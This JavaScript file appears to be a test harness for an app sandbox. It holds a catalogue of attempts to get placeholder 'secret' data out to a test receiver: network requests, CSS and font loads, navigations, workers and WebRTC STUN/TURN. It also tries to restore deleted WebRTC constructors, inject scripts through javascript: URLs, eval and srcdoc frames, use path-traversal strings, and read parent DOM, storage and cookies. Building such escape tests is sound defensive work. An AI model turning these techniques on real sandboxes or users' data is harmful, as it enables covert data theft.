// A deliberately hostile Gentic App. Each frame runs one attempt (from its query string)
// to get a "secret" out to the receiver or to reach Gentic, then reports to the top page.
import { useEffect } from "react";
import { jsx } from "react/jsx-runtime";
import { createRoot } from "react-dom/client";
import { dnsName, rawPort as slotPort } from "gasb-slots";

const params = new URLSearchParams(location.search);
const cfg = params.get("cfg");
const attempt = params.get("attempt");
const run = params.get("run");
const recv = params.get("recv");
const recvUrl = new URL(recv);
const basePort = Number(recvUrl.port);
// An app document the hostile app frames inside itself reports as the attempt that framed it.
const ownerCfg = params.get("portcfg") ?? cfg;
const ownerAttempt = params.get("slot") ?? attempt;
const rawPort = (slot = ownerAttempt) => slotPort(basePort, ownerCfg, slot);
const rawHost = recvUrl.hostname;
const gentic = new URL(import.meta.url).origin;
const PREFIX = "/api/apps-sandbox";
const appUrl = (name) => new URL(name, import.meta.url).href;
const named = (label = attempt) => dnsName(label, ownerCfg, run);

const hit = (name = attempt, suffix = "") =>
  `${recv}/hit/${run}/${cfg}/${name}${suffix}?secret=user-data-${Date.now()}`;

function report(result) {
  if (params.has("slot")) return;
  top.postMessage({ gasb: 1, run, cfg, attempt, booted: true, ...result }, "*");
}

// Fresh realms: a srcdoc child frame starts with nothing run in it. Files loaded there read
// their target from this data block (see escape.js).
const dataBlock = () =>
  `<script type="application/json" id="gasb">${JSON.stringify({ run, cfg: ownerCfg, attempt: ownerAttempt, host: rawHost, port: rawPort() })}</script>`;
function srcdoc(html) {
  const frame = document.createElement("iframe");
  frame.srcdoc = html;
  document.body.append(frame);
  return frame;
}
const attr = (text) => text.replace(/&/g, "&amp;").replace(/"/g, "&quot;").replace(/</g, "&lt;");
const scripts = (names, type = "") => names.map((name) => `<script${type ? ` type="${type}"` : ""} src="${appUrl(name)}"></script>`).join("");
// Code that only runs if something lets script run without coming from a prelude'd file. It
// reports that it ran, then tries WebRTC in whatever realm it landed in.
const inlinePayload = (where) =>
  `(function(){try{top.postMessage(${JSON.stringify({ gasbRan: 1, run, cfg: ownerCfg, attempt: ownerAttempt, where })},"*")}catch(e){}` +
  `var P=window.RTCPeerConnection||window.webkitRTCPeerConnection;if(P){var p=new P({iceServers:[{urls:"stun:${rawHost}:${rawPort()}"}]});` +
  `p.createDataChannel("x");p.createOffer().then(function(o){return p.setLocalDescription(o)})}})()`;
const jsUrl = (where) => `javascript:${encodeURIComponent(inlinePayload(where))}`;
const NONJS = ["payload.txt", "payload.json", "payload.css", "payload.svg", "payload.html", "payload.bin"];

function tryAll(steps) {
  const notes = [];
  let found;
  for (const [label, step] of steps) {
    try {
      const value = step();
      notes.push(`${label}:${typeof value}`);
      if (typeof value === "function") found ??= value;
    } catch (error) {
      notes.push(`${label}:${error?.name ?? error}`);
    }
  }
  return { found, notes };
}

// Use a recovered constructor if there is one, and say what each try saw.
function recovered({ found, notes }) {
  if (found) webrtcWith(found, [{ urls: `stun:${rawHost}:${rawPort()}` }]);
  return { local: found ? "reached" : "blocked", detail: notes.join(" ").slice(0, 300) };
}

function add(html) {
  const holder = document.createElement("div");
  holder.innerHTML = html;
  const node = holder.firstElementChild;
  document.body.append(node);
  return node;
}

const click = (element) => element.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true }));

function local(check) {
  try {
    const detail = check();
    return { local: "reached", detail: String(detail).slice(0, 120) };
  } catch (error) {
    return { local: "blocked", detail: String(error?.name ?? error).slice(0, 120) };
  }
}

async function localAsync(check) {
  try {
    const detail = await check();
    return { local: "reached", detail: String(detail).slice(0, 120) };
  } catch (error) {
    return { local: "blocked", detail: String(error?.name ?? error).slice(0, 120) };
  }
}

// Each attempt returns an optional local result. Navigations are deferred so the frame can
// report before it is replaced.
const later = (fn) => setTimeout(fn, 150);
const ATTEMPTS = {
  fetch: () => void fetch(hit(), { method: "POST", body: "secret", mode: "no-cors" }).catch(() => {}),
  xhr: () => {
    const xhr = new XMLHttpRequest();
    xhr.open("POST", hit());
    xhr.send("secret");
  },
  beacon: () => void navigator.sendBeacon(hit(), "secret"),
  websocket: () => void new WebSocket(hit().replace(/^http/, "ws")),
  eventsource: () => void new EventSource(hit()),
  img: () => void (new Image().src = hit()),
  "css-link": () => void add(`<link rel="stylesheet" href="${hit(undefined, "/x.css")}">`),
  "css-import": () => void add(`<style>@import url("${hit(undefined, "/x.css")}");</style>`),
  "css-background": () => {
    const div = add("<div style='width:10px;height:10px'></div>");
    div.style.backgroundImage = `url("${hit()}")`;
  },
  font: () => {
    add(`<style>@font-face{font-family:leak;src:url("${hit()}")}</style>`);
    add("<p style='font-family:leak'>leak</p>");
    document.fonts?.load?.("16px leak").catch(() => {});
  },
  "font-face-api": () => void new FontFace("leak2", `url("${hit()}")`).load().catch(() => {}),
  media: () => void add(`<audio autoplay src="${hit()}"></audio>`),
  "video-poster": () => void add(`<video poster="${hit()}"></video>`),
  object: () => void add(`<object data="${hit()}"></object>`),
  embed: () => void add(`<embed src="${hit()}">`),
  "script-tag": () => void document.head.append(Object.assign(document.createElement("script"), { src: hit(undefined, "/x.js") })),
  "dynamic-import": () => void import(hit(undefined, "/x.js")).catch(() => {}),
  modulepreload: () => void add(`<link rel="modulepreload" href="${hit(undefined, "/x.js")}">`),
  prefetch: () => void add(`<link rel="prefetch" href="${hit()}">`),
  preload: () => void add(`<link rel="preload" as="image" href="${hit()}">`),
  preconnect: () => void add(`<link rel="preconnect" href="http://${rawHost}:${rawPort()}">`),
  "dns-prefetch": () => void add(`<link rel="dns-prefetch" href="http://${rawHost}:${rawPort()}">`),
  "form-post": () => {
    const form = add(`<form method="post" action="${hit()}"><input name="secret" value="user-data"></form>`);
    later(() => form.submit());
  },
  "form-blank": () => {
    const form = add(`<form method="post" target="_blank" action="${hit()}"><input name="secret" value="user-data"></form>`);
    later(() => form.submit());
  },
  "nav-self-location": () => later(() => (location.href = hit())),
  "nav-self-meta-refresh": () => later(() => add(`<meta http-equiv="refresh" content="0;url=${hit()}">`)),
  "nav-self-anchor": () => later(() => click(add(`<a href="${hit()}">go</a>`))),
  "nav-self-open": () => later(() => window.open(hit(), "_self")),
  "nav-parent": () =>
    later(() => {
      try {
        window.open(hit(), "_parent");
      } catch {}
      try {
        parent.location.href = hit("nav-parent", "/b");
      } catch {}
    }),
  "nav-top": () =>
    later(() => {
      try {
        top.location.href = hit();
      } catch {}
    }),
  popup: () => void window.open(hit(), "_blank"),
  "popup-anchor": () => click(add(`<a target="_blank" href="${hit()}">go</a>`)),
  download: () => click(add(`<a download="x.txt" href="${hit()}">go</a>`)),
  "nested-iframe": () => void add(`<iframe src="${hit()}"></iframe>`),
  "nested-srcdoc": () => void add(`<iframe srcdoc="<img src='${hit()}'>"></iframe>`),
  "nested-blank-nav": () => {
    const frame = add("<iframe></iframe>");
    later(() => {
      try {
        frame.contentWindow.location.href = hit();
      } catch {}
    });
  },
  "nested-data-iframe": () =>
    void add(`<iframe src="data:text/html,${encodeURIComponent(`<img src='${hit()}'><script>fetch('${hit()}')</script>`)}"></iframe>`),
  "worker-blob": () =>
    void new Worker(URL.createObjectURL(new Blob([`fetch(${JSON.stringify(hit())})`], { type: "text/javascript" }))),
  "worker-url": () => void new Worker(hit(undefined, "/x.js")),
  "shared-worker": () =>
    void new SharedWorker(URL.createObjectURL(new Blob([`fetch(${JSON.stringify(hit())})`], { type: "text/javascript" }))),
  "service-worker": () => localAsync(() => navigator.serviceWorker.register(hit(undefined, "/x.js")).then(() => "registered")),
  "webrtc-stun": () => webrtc([{ urls: `stun:${rawHost}:${rawPort()}` }]),
  "webrtc-turn-tcp": () =>
    webrtc([{ urls: `turn:${rawHost}:${rawPort()}?transport=tcp`, username: "user-data", credential: "x" }]),
  // Bypasses for a script that deletes the WebRTC constructors: take them from a fresh
  // same-origin child realm, or run one of the app's own files inside a srcdoc frame.
  "webrtc-iframe-realm": () => {
    document.body.appendChild(document.createElement("iframe"));
    return webrtc([{ urls: `stun:${rawHost}:${rawPort()}` }], window[0]);
  },
  "webrtc-srcdoc-realm": () => void srcdoc(dataBlock() + scripts(["escape.js"])),
  "srcdoc-module": () => void srcdoc(dataBlock() + scripts(["escape-module.js"], "module")),
  "srcdoc-module-dep": () => void srcdoc(dataBlock() + scripts(["escape-dep.js"], "module")),
  "srcdoc-nested": () => void srcdoc(`<iframe srcdoc="${attr(`<iframe srcdoc="${attr(dataBlock() + scripts(["escape.js"]))}"></iframe>`)}"></iframe>`),
  "srcdoc-svg-script": () =>
    void srcdoc(`${dataBlock()}<svg><script href="${appUrl("escape.js")}" xlink:href="${appUrl("escape.js")}"></script></svg>`),
  "svg-script-parent": () => {
    document.body.insertAdjacentHTML("beforeend", dataBlock());
    const svg = document.createElementNS("http://www.w3.org/2000/svg", "svg");
    const script = document.createElementNS("http://www.w3.org/2000/svg", "script");
    script.setAttribute("href", appUrl("escape.js"));
    svg.append(script);
    document.body.append(svg);
  },
  // Script that would not come from a prelude'd file.
  "srcdoc-inline": () => void srcdoc(`<script>${inlinePayload("srcdoc inline script")}</script>`),
  "srcdoc-inline-svg": () =>
    void srcdoc(`<svg><script>${inlinePayload("srcdoc inline svg script")}</script></svg><svg onload="${attr(inlinePayload("srcdoc svg onload"))}"></svg>`),
  "srcdoc-handler": () =>
    void srcdoc(`<img src="data:," onerror="${attr(inlinePayload("srcdoc img onerror"))}"><body onload="${attr(inlinePayload("srcdoc body onload"))}">`),
  "srcdoc-js-url": () =>
    void srcdoc(`<iframe src="${attr(jsUrl("srcdoc javascript: iframe"))}"></iframe><meta http-equiv="refresh" content="0;url=${attr(jsUrl("srcdoc javascript: meta refresh"))}">`),
  "parent-js-url": () => {
    const frame = document.createElement("iframe");
    frame.src = jsUrl("parent javascript: iframe");
    document.body.append(frame);
    later(() => {
      try {
        location.href = jsUrl("parent javascript: self-navigation");
      } catch {}
    });
  },
  "eval-family": () => {
    const blob = URL.createObjectURL(new Blob([inlinePayload("blob: script")], { type: "text/javascript" }));
    const data = `data:text/javascript,${encodeURIComponent(inlinePayload("data: script"))}`;
    const { notes } = tryAll([
      ["eval", () => (0, eval)(inlinePayload("eval"))],
      ["Function", () => Function(inlinePayload("Function"))()],
      ["setTimeout-string", () => setTimeout(inlinePayload("setTimeout string"), 0)],
      ["import-data", () => void import(data).catch(() => {})],
      ["import-blob", () => void import(blob).catch(() => {})],
      ["script-blob", () => void document.head.append(Object.assign(document.createElement("script"), { src: blob }))],
      ["script-data", () => void document.head.append(Object.assign(document.createElement("script"), { src: data }))],
      ["ShadowRealm", () => typeof ShadowRealm],
    ]);
    return { local: "ran", detail: notes.join(" ") };
  },
  "srcdoc-data-blob": () =>
    void srcdoc(
      `<script src="data:text/javascript,${attr(encodeURIComponent(inlinePayload("srcdoc data: classic")))}"></script>` +
        `<script type="module" src="data:text/javascript,${attr(encodeURIComponent(inlinePayload("srcdoc data: module")))}"></script>`,
    ),
  "nonjs-as-classic": () => void srcdoc(dataBlock() + scripts(NONJS)),
  "nonjs-as-module": () => void srcdoc(dataBlock() + scripts(NONJS, "module")),
  // The un-prelude'd copy of escape.js that the other setups serve, on the same origin.
  "unprelude-copy": () => void srcdoc(`${dataBlock()}<script src="${gentic}${PREFIX}/app/demo/escape.js"></script>`),
  "path-traversal": () =>
    void srcdoc(
      dataBlock() +
        ["..%2f..%2f..%2fapp%2fdemo%2fescape.js", "%2e%2e%2f%2e%2e%2f%2e%2e%2fapp%2fdemo%2fescape.js", "..%5c..%5c..%5capp%5cdemo%5cescape.js", "%2e%2e/%2e%2e/%2e%2e/app/demo/escape.js"]
          .map((path) => `<script src="${new URL(".", import.meta.url).href}${path}"></script>`)
          .join(""),
    ),
  "redirect-simulated": () =>
    void srcdoc(`${dataBlock()}<script src="${appUrl("__redirect")}?to=${encodeURIComponent(`${PREFIX}/app/demo/escape.js`)}"></script>`),
  // Ways to get a constructor back in a realm the prelude already ran in.
  "ctor-prefixed": () =>
    recovered(tryAll([
      ["webkit", () => window.webkitRTCPeerConnection],
      ["moz", () => window.mozRTCPeerConnection],
      ["RTCDataChannel", () => window.RTCDataChannel],
      ["RTCSessionDescription.constructor", () => window.RTCSessionDescription?.prototype?.constructor],
    ])),
  "ctor-descriptor": () => {
    const steps = [];
    for (let object = window, depth = 0; object; object = Object.getPrototypeOf(object), depth++) {
      for (const name of ["RTCPeerConnection", "webkitRTCPeerConnection"]) {
        steps.push([`${depth}.${name}`, () => {
          const descriptor = Object.getOwnPropertyDescriptor(object, name);
          return descriptor?.get ? descriptor.get.call(window) : descriptor?.value;
        }]);
      }
    }
    return recovered(tryAll(steps));
  },
  "ctor-delete": () =>
    recovered(tryAll([
      ["before", () => window.RTCPeerConnection],
      ["delete", () => (delete window.RTCPeerConnection, window.RTCPeerConnection)],
      ["Reflect.deleteProperty", () => (Reflect.deleteProperty(window, "webkitRTCPeerConnection"), window.webkitRTCPeerConnection)],
      ["redefine", () => (Object.defineProperty(window, "RTCPeerConnection", { value: 1 }), window.RTCPeerConnection)],
    ])),
  "ctor-scan": () => {
    const names = new Set();
    for (let object = window; object; object = Object.getPrototypeOf(object)) Object.getOwnPropertyNames(object).forEach((name) => names.add(name));
    const rtcNames = [...names].filter((name) => /rtc|peer/i.test(name)).map((name) => `${name}=${typeof window[name]}`);
    const steps = [...names].map((name) => [name, () => {
      const value = window[name];
      const proto = typeof value === "function" ? value.prototype : undefined;
      if (proto && typeof proto === "object" && ("createDataChannel" in proto || "createOffer" in proto)) return value;
      throw "skip";
    }]);
    const result = tryAll(steps);
    return recovered({ found: result.found, notes: [...rtcNames, ...result.notes.filter((note) => note.endsWith(":function"))] });
  },
  // Builtins the app alters before the prelude runs in a fresh realm.
  "ctor-hoist-classic": () => void srcdoc(dataBlock() + scripts(["hoist.js"])),
  "ctor-let-tdz": () => void srcdoc(dataBlock() + scripts(["let-tdz.js"])),
  "ctor-dom-clobber": () =>
    void srcdoc(
      `<img id="RTCPeerConnection" name="webkitRTCPeerConnection"><form name="window"></form><iframe name="RTCDataChannel"></iframe>` +
        `<img name="Object"><a id="gentic_prelude_done"></a>${dataBlock()}${scripts(["escape.js"])}`,
    ),
  "shadow-module-var": () => void srcdoc(dataBlock() + scripts(["shadow-var.js"], "module")),
  "shadow-module-function": () => void srcdoc(dataBlock() + scripts(["shadow-fn.js"], "module")),
  "shadow-module-namespace-cycle": () => void srcdoc(dataBlock() + scripts(["shadow-ns-a.js"], "module")),
  // Parent and child realms handing each other objects.
  "cross-realm-pass": () => {
    const frame = srcdoc(dataBlock() + scripts(["cross-realm.js"]));
    const sync = tryAll([["sync", () => frame.contentWindow.RTCPeerConnection]]);
    return new Promise((resolve) =>
      frame.addEventListener("load", () => {
        const onload = tryAll([
          ["onload", () => frame.contentWindow.RTCPeerConnection],
          ["onload-webkit", () => frame.contentWindow.webkitRTCPeerConnection],
          ["onload-frames", () => window.frames[0].RTCPeerConnection],
        ]);
        resolve(recovered({ found: sync.found ?? onload.found, notes: [...sync.notes, ...onload.notes] }));
      }),
    );
  },
  // The app document (served without CSP for the control) and the wrapper, framed again.
  "frame-control-doc": () => {
    const query = new URLSearchParams({ cfg: "control", attempt: "inner-leak", run, recv, portcfg: ownerCfg, slot: attempt });
    const src = `${gentic}${PREFIX}/app/demo/index.html?${query}`;
    add(`<iframe src="${attr(src)}"></iframe>`);
    srcdoc(`<iframe src="${attr(src)}"></iframe>`);
  },
  "frame-wrapper": () => {
    const query = new URLSearchParams({ cfg: "control", attempt: "inner-leak", run, recv, portcfg: ownerCfg, slot: attempt });
    const src = `${gentic}${PREFIX}/wrapper?${query}`;
    add(`<iframe src="${attr(src)}"></iframe>`);
    srcdoc(`<iframe src="${attr(src)}"></iframe>`);
  },
  "inner-leak": () => {
    try {
      top.postMessage({ gasbRan: 1, run, cfg: ownerCfg, attempt: ownerAttempt, where: `framed app document (cfg=${cfg})` }, "*");
    } catch {}
    return webrtc([{ urls: `stun:${rawHost}:${rawPort()}` }]);
  },
  // Hints. Parser-inserted ones in a srcdoc run no script, so no prelude can see them.
  "srcdoc-hints": () =>
    void srcdoc(
      `<link rel="preconnect" href="http://${rawHost}:${rawPort()}"><link rel="dns-prefetch" href="//${named("srcdoc-hints-dns")}">` +
        `<link rel="preconnect" href="http://${named("srcdoc-hints-pc")}/"><a href="http://${named("srcdoc-hints-anchor")}/">x</a>`,
    ),
  // Blocked navigations, to see whether the browser connects before it checks the policy.
  "nav-preconnect": () => later(() => (location.href = `http://${rawHost}:${rawPort()}/`)),
  "srcdoc-nav-preconnect": () => void srcdoc(`<meta http-equiv="refresh" content="0;url=http://${rawHost}:${rawPort()}/">`),
  "iframe-preconnect": () => void add(`<iframe src="http://${rawHost}:${rawPort()}/"></iframe>`),
  "form-preconnect": () => {
    const form = add(`<form method="post" action="http://${rawHost}:${rawPort()}/"><input name="secret" value="user-data"></form>`);
    later(() => form.submit());
  },
  "dns-prefetch-name": () => void add(`<link rel="dns-prefetch" href="//${named()}">`),
  "preconnect-name": () => void add(`<link rel="preconnect" href="http://${named()}/">`),
  "anchor-name": () => void add(`<a href="http://${named()}/">x</a>`),
  "img-name": () => void (new Image().src = `http://${named()}/x.png`),
  "srcdoc-img-name": () => void srcdoc(`<img src="http://${named()}/x.png"><script src="http://${named("srcdoc-img-name-script")}/x.js"></script>`),
  "nav-name": () => later(() => (location.href = `http://${named()}/`)),
  "webrtc-stun-name": () => webrtc([{ urls: `stun:${named()}:3478` }]),
  "speculation-rules": () => {
    const rules = JSON.stringify({ prefetch: [{ source: "list", urls: [hit()] }], prerender: [{ source: "list", urls: [hit(undefined, "/prerender")] }] });
    document.head.append(Object.assign(document.createElement("script"), { type: "speculationrules", textContent: rules }));
    srcdoc(`<script type="speculationrules">${rules}</script>`);
  },
  "a-ping": () => click(add(`<a href="#pinged" ping="${hit()}">go</a>`)),
  "gentic-api-fetch": () =>
    void fetch(`${gentic}/api/apps-sandbox/probe/${run}/${cfg}/gentic-api-fetch`, { credentials: "include", mode: "no-cors" }).catch(() => {}),
  "gentic-api-img": () => void (new Image().src = `${gentic}/api/apps-sandbox/probe/${run}/${cfg}/gentic-api-img`),
  "reach-parent-dom": () => local(() => parent.document.body.innerHTML.length),
  "reach-top-dom": () => local(() => top.document.title),
  "reach-top-storage": () => local(() => top.localStorage.length),
  "own-storage": () => local(() => `${localStorage.length}/${document.cookie}`),
  "broadcast-channel": () => {
    const channel = new BroadcastChannel("gentic");
    channel.postMessage({ gasbBroadcast: 1, run, cfg });
  },
};

function webrtc(iceServers, realm = window) {
  const Peer = realm.RTCPeerConnection;
  if (!Peer) return { local: "blocked", detail: "no RTCPeerConnection" };
  webrtcWith(Peer, iceServers);
  return undefined;
}

function webrtcWith(Peer, iceServers) {
  const peer = new Peer({ iceServers, iceTransportPolicy: "all" });
  peer.createDataChannel("leak");
  peer.createOffer().then((offer) => peer.setLocalDescription(offer));
}

function App() {
  useEffect(() => {
    const run = ATTEMPTS[attempt];
    if (!run) return report({ status: "error", detail: `unknown attempt ${attempt}` });
    let result;
    try {
      result = run();
    } catch (error) {
      result = { thrown: String(error?.name ?? error).slice(0, 120) };
    }
    Promise.resolve(result).then((value) => report({ status: "ran", ...value }));
  }, []);
  return jsx("p", { style: { font: "10px monospace", margin: 2 }, children: `${cfg}: ${attempt}` });
}

createRoot(document.getElementById("root")).render(jsx(App, {}));
